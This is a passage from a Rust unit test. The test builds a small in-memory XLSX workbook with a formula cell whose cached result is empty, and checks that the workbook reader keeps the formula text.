            zip.start_file("xl/_rels/workbook.xml.rels", opts).unwrap();
            zip.write_all(br#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/></Relationships>"#).unwrap();
            zip.start_file("xl/worksheets/sheet1.xml", opts).unwrap();
            zip.write_all(br#"<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><v>1</v></c></row><row r="2"><c r="B2" t="str"><f>IF(A2="","",A2*2)</f><v></v></c></row></sheetData></worksheet>"#).unwrap();
            zip.finish().unwrap();
        }
        let raw = cursor.into_inner();
        let sheets = read_workbook(&raw).unwrap();
        let formula_cell = sheets[0]
            .rows
            .iter()
            .find(|r| r.number == 2)
            .and_then(|r| r.cells.iter().find(|c| c.column == 1))
            .expect("formula cell with empty string cached result must be preserved");
        assert_eq!(
            formula_cell.formula.as_deref(),
            Some(r#"IF(A2="","",A2*2)"#)
        );
    }
}
